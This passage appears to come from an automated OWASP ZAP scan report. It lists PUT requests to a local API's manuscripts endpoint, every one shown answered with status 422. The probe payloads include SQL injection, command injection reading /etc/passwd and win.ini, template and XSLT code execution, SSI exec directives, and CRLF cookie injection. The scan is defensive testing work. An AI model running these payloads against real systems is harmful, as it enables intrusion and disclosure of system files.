  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/artifact_id
  * Node Name: `http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/artifact_id ()("5;URL='https://3961648764233203994.owasp.org'")`
  * Method: `PUT`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/artifact_id
  * Node Name: `http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/artifact_id ()("5;URL='https://3961648764233203994.owasp.org/?John Doe'")`
  * Method: `PUT`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/artifact_id
  * Node Name: `http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/artifact_id ()(";")`
  * Method: `PUT`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/artifact_id
  * Node Name: `http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/artifact_id ()(";print(chr(122).chr(97).chr(112).chr(95).chr(116).chr(111).chr(107).chr(101).chr(110));")`
  * Method: `PUT`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/artifact_id
  * Node Name: `http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/artifact_id ()("<!--")`
  * Method: `PUT`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/artifact_id
  * Node Name: `http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/artifact_id ()("<!--#EXEC cmd=\"dir \\\"-->")`
  * Method: `PUT`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/artifact_id
  * Node Name: `http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/artifact_id ()("<!--#EXEC cmd=\"ls /\"-->")`
  * Method: `PUT`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/artifact_id
  * Node Name: `http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/artifact_id ()("<")`
  * Method: `PUT`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/artifact_id
  * Node Name: `http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/artifact_id ()("<#assign ex=\"freemarker.template.utility.Execute\"?new()> ${ ex(\"sleep 15\") }")`
  * Method: `PUT`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/artifact_id
  * Node Name: `http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/artifact_id ()("<%= global.process.mainModule.require('child_process').execSync('sleep 15').toString()%>")`
  * Method: `PUT`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/artifact_id
  * Node Name: `http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/artifact_id ()("<%=%x(sleep 15)%>")`
  * Method: `PUT`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/artifact_id
  * Node Name: `http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/artifact_id ()("<xsl:value-of select=\"document('http://naive-api:22')\"/>")`
  * Method: `PUT`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/artifact_id
  * Node Name: `http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/artifact_id ()("<xsl:value-of select=\"php:function('exec','erroneous_command 2>&amp;1')\"/>")`
  * Method: `PUT`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/artifact_id
  * Node Name: `http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/artifact_id ()("<xsl:value-of select=\"system-property('xsl:vendor')\"/>")`
  * Method: `PUT`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/artifact_id
  * Node Name: `http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/artifact_id ()("<xsl:value-of select=\"system-property('xsl:vendor')\"/><!--")`
  * Method: `PUT`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/artifact_id
  * Node Name: `http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/artifact_id ()("<xsl:variable name=\"rtobject\" select=\"runtime:getRuntime()\"/>\n<xsl:variable name=\"process\" select=\"runtime:exec($rtobject,'erroneous_command')\"/>\n<xsl:variable name=\"waiting\" select=\"process:waitFor($process)\"/>\n<xsl:value-of select=\"$process\"/>")`
  * Method: `PUT`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/artifact_id
  * Node Name: `http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/artifact_id ()("John Doe AND 1=1 -- ")`
  * Method: `PUT`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/artifact_id
  * Node Name: `http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/artifact_id ()("John Doe AND 1=2 -- ")`
  * Method: `PUT`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/artifact_id
  * Node Name: `http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/artifact_id ()("John Doe OR 1=1 -- ")`
  * Method: `PUT`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/artifact_id
  * Node Name: `http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/artifact_id ()("John Doe UNION ALL select NULL -- ")`
  * Method: `PUT`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/artifact_id
  * Node Name: `http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/artifact_id ()("John Doe")`
  * Method: `PUT`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/artifact_id
  * Node Name: `http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/artifact_id ()("John Doe&cat /etc/passwd&")`
  * Method: `PUT`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/artifact_id
  * Node Name: `http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/artifact_id ()("John Doe&type %SYSTEMROOT%\\win.ini")`
  * Method: `PUT`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/artifact_id
  * Node Name: `http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/artifact_id ()("John Doe' AND '1'='1' -- ")`
  * Method: `PUT`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/artifact_id
  * Node Name: `http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/artifact_id ()("John Doe' AND '1'='2' -- ")`
  * Method: `PUT`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/artifact_id
  * Node Name: `http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/artifact_id ()("John Doe' OR '1'='1' -- ")`
  * Method: `PUT`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/artifact_id
  * Node Name: `http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/artifact_id ()("John Doe' UNION ALL select NULL -- ")`
  * Method: `PUT`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/artifact_id
  * Node Name: `http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/artifact_id ()("John Doe'")`
  * Method: `PUT`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/artifact_id
  * Node Name: `http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/artifact_id ()("John Doe'&cat /etc/passwd&'")`
  * Method: `PUT`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/artifact_id
  * Node Name: `http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/artifact_id ()("John Doe'&type %SYSTEMROOT%\\win.ini&'")`
  * Method: `PUT`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/artifact_id
  * Node Name: `http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/artifact_id ()("John Doe'(")`
  * Method: `PUT`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/artifact_id
  * Node Name: `http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/artifact_id ()("John Doe') UNION ALL select NULL -- ")`
  * Method: `PUT`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/artifact_id
  * Node Name: `http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/artifact_id ()("John Doe';cat /etc/passwd;'")`
  * Method: `PUT`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/artifact_id
  * Node Name: `http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/artifact_id ()("John Doe';get-help")`
  * Method: `PUT`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/artifact_id
  * Node Name: `http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/artifact_id ()("John Doe'|type %SYSTEMROOT%\\win.ini")`
  * Method: `PUT`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/artifact_id
  * Node Name: `http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/artifact_id ()("John Doe) UNION ALL select NULL -- ")`
  * Method: `PUT`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/artifact_id
  * Node Name: `http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/artifact_id ()("John Doe;")`
  * Method: `PUT`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/artifact_id
  * Node Name: `http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/artifact_id ()("John Doe;cat /etc/passwd;")`
  * Method: `PUT`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/artifact_id
  * Node Name: `http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/artifact_id ()("John Doe;get-help #")`
  * Method: `PUT`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/artifact_id
  * Node Name: `http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/artifact_id ()("John Doe;get-help")`
  * Method: `PUT`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/artifact_id
  * Node Name: `http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/artifact_id ()("John Doe\" UNION ALL select NULL -- ")`
  * Method: `PUT`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/artifact_id
  * Node Name: `http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/artifact_id ()("John Doe\"")`
  * Method: `PUT`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/artifact_id
  * Node Name: `http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/artifact_id ()("John Doe\"&cat /etc/passwd&\"")`
  * Method: `PUT`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/artifact_id
  * Node Name: `http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/artifact_id ()("John Doe\"&type %SYSTEMROOT%\\win.ini&\"")`
  * Method: `PUT`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/artifact_id
  * Node Name: `http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/artifact_id ()("John Doe\";cat /etc/passwd;\"")`
  * Method: `PUT`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/artifact_id
  * Node Name: `http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/artifact_id ()("John Doe\";get-help")`
  * Method: `PUT`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/artifact_id
  * Node Name: `http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/artifact_id ()("John Doe\"|type %SYSTEMROOT%\\win.ini")`
  * Method: `PUT`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/artifact_id
  * Node Name: `http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/artifact_id ()("John Doe|type %SYSTEMROOT%\\win.ini")`
  * Method: `PUT`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/artifact_id
  * Node Name: `http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/artifact_id ()("Set-cookie: Tamper=2e446a59-1fa7-4491-93fe-aceb7d1864d8")`
  * Method: `PUT`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/artifact_id
  * Node Name: `http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/artifact_id ()("URL='http://3961648764233203994.owasp.org'")`
  * Method: `PUT`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/artifact_id
  * Node Name: `http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/artifact_id ()("ZAP %1!s%2!s%3!s%4!s%5!s%6!s%7!s%8!s%9!s%10!s%11!s%12!s%13!s%14!s%15!s%16!s%17!s%18!s%19!s%20!s%21!n%22!n%23!n%24!n%25!n%26!n%27!n%28!n%29!n%30!n%31!n%32!n%33!n%34!n%35!n%36!n%37!n%38!n%39!n%40!n\n")`
  * Method: `PUT`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/artifact_id
  * Node Name: `http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/artifact_id ()("ZAP")`
  * Method: `PUT`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/artifact_id
  * Node Name: `http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/artifact_id ()("ZAP%n%s%n%s%n%s%n%s%n%s%n%s%n%s%n%s%n%s%n%s%n%s%n%s%n%s%n%s%n%s%n%s%n%s%n%s%n%s%n%s\n")`
  * Method: `PUT`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/artifact_id
  * Node Name: `http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/artifact_id ()("\"")`
  * Method: `PUT`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/artifact_id
  * Node Name: `http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/artifact_id ()("\"'")`
  * Method: `PUT`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/artifact_id
  * Node Name: `http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/artifact_id ()("\"+response.write(50,467*66,935)+\"")`
  * Method: `PUT`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/artifact_id
  * Node Name: `http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/artifact_id ()("\"/><xsl:value-of select=\"system-property('xsl:vendor')\"/><!--")`
  * Method: `PUT`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/artifact_id
  * Node Name: `http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/artifact_id ()("\";print(chr(122).chr(97).chr(112).chr(95).chr(116).chr(111).chr(107).chr(101).chr(110));$var=\"")`
  * Method: `PUT`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/artifact_id
  * Node Name: `http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/artifact_id ()("\"><!--#EXEC cmd=\"dir \\\"--><")`
  * Method: `PUT`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/artifact_id
  * Node Name: `http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/artifact_id ()("\"><!--#EXEC cmd=\"ls /\"--><")`
  * Method: `PUT`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/artifact_id
  * Node Name: `http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/artifact_id ()("]]>")`
  * Method: `PUT`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/artifact_id
  * Node Name: `http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/artifact_id ()("aAfhesicnaueqrwnYbFDddiNmcxaQEeeLvKxgfPatfLeXaOmJGiydNRhxeAZnMMRaEpDoSmSdXRNhxtFIJwxchKYBtKPmugyaYMiQyKnMRuyMPBfRBdUfxjbXUPncQACyNfDgymXXJnpuUtRUUOogRFxRLPNPtxUWppIMxjDRMMXXMKLJFaFIOZZnxPQoagQUhVqarJLMPatqtfAwcXonrEEQsPeKGdxTPteVYLvxXuGJTtwMwYfMEqFNdEOjkuSjAwlpwlbvUYtLgDoflCLbobLRstKYHcgiHFMEnHVkrICnqNpiQBwUSCiSKnNBnBhQwrROiWiLRfyqaKgseYWOCJVigqdAVyLgufENcdGcNqEueDFPYiAsATmwpKeKlcScYbPGNFOCynpbkwTeJSPeLfxdnNBVuglkEvRNUgdikGcYiPttcGhFYSgeMSqMZKfWhOZTerqAumLWxuEmFgXnmTHVoaCiChmCgbrnTkCDRGeiXsjPKZAbfxxAfZWdhb)`
  * Method: `PUT`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/artifact_id
  * Node Name: `http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/artifact_id ()("any?\nSet-cookie: Tamper=2e446a59-1fa7-4491-93fe-aceb7d1864d8")`
  * Method: `PUT`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/artifact_id
  * Node Name: `http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/artifact_id ()("any?\r\nSet-cookie: Tamper=2e446a59-1fa7-4491-93fe-aceb7d1864d8")`
  * Method: `PUT`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/artifact_id
  * Node Name: `http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/artifact_id ()("any?\r\nSet-cookie: Tamper=2e446a59-1fa7-4491-93fe-aceb7d1864d8\r\n")`
  * Method: `PUT`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/artifact_id
  * Node Name: `http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/artifact_id ()("any\nSet-cookie: Tamper=2e446a59-1fa7-4491-93fe-aceb7d1864d8")`
  * Method: `PUT`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/artifact_id
  * Node Name: `http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/artifact_id ()("any\r\nSet-cookie: Tamper=2e446a59-1fa7-4491-93fe-aceb7d1864d8")`
  * Method: `PUT`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/artifact_id
  * Node Name: `http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/artifact_id ()("any\r\nSet-cookie: Tamper=2e446a59-1fa7-4491-93fe-aceb7d1864d8\r\n")`
  * Method: `PUT`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/artifact_id
  * Node Name: `http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/artifact_id ()("cat /etc/passwd")`
  * Method: `PUT`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/artifact_id
  * Node Name: `http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/artifact_id ()("get-help")`
  * Method: `PUT`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/artifact_id
  * Node Name: `http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/artifact_id ()("http://\\3961648764233203994.owasp.org")`
  * Method: `PUT`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/artifact_id
  * Node Name: `http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/artifact_id ()("http://www.google.com")`
  * Method: `PUT`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/artifact_id
  * Node Name: `http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/artifact_id ()("http://www.google.com/")`
  * Method: `PUT`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/artifact_id
  * Node Name: `http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/artifact_id ()("http://www.google.com/search?q=ZAP")`
  * Method: `PUT`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/artifact_id
  * Node Name: `http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/artifact_id ()("http://www.google.com:80/")`
  * Method: `PUT`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/artifact_id
  * Node Name: `http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/artifact_id ()("http://www.google.com:80/search?q=ZAP")`
  * Method: `PUT`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/artifact_id
  * Node Name: `http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/artifact_id ()("https://3961648764233203994%2eowasp%2eorg")`
  * Method: `PUT`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/artifact_id
  * Node Name: `http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/artifact_id ()("https://3961648764233203994.owasp.org")`
  * Method: `PUT`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/artifact_id
  * Node Name: `http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/artifact_id ()("https://3961648764233203994.owasp.org/?John Doe")`
  * Method: `PUT`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/artifact_id
  * Node Name: `http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/artifact_id ()("https://\\3961648764233203994.owasp.org")`
  * Method: `PUT`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/artifact_id
  * Node Name: `http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/artifact_id ()("response.write(50,467*66,935)")`
  * Method: `PUT`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/artifact_id
  * Node Name: `http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/artifact_id ()("system-property('xsl:vendor')/>")`
  * Method: `PUT`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/artifact_id
  * Node Name: `http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/artifact_id ()("type %SYSTEMROOT%\\win.ini")`
  * Method: `PUT`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/artifact_id
  * Node Name: `http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/artifact_id ()("www.google.com")`
  * Method: `PUT`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/artifact_id
  * Node Name: `http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/artifact_id ()("www.google.com/")`
  * Method: `PUT`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/artifact_id
  * Node Name: `http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/artifact_id ()("www.google.com/search?q=ZAP")`
  * Method: `PUT`
  * Parameter: ``
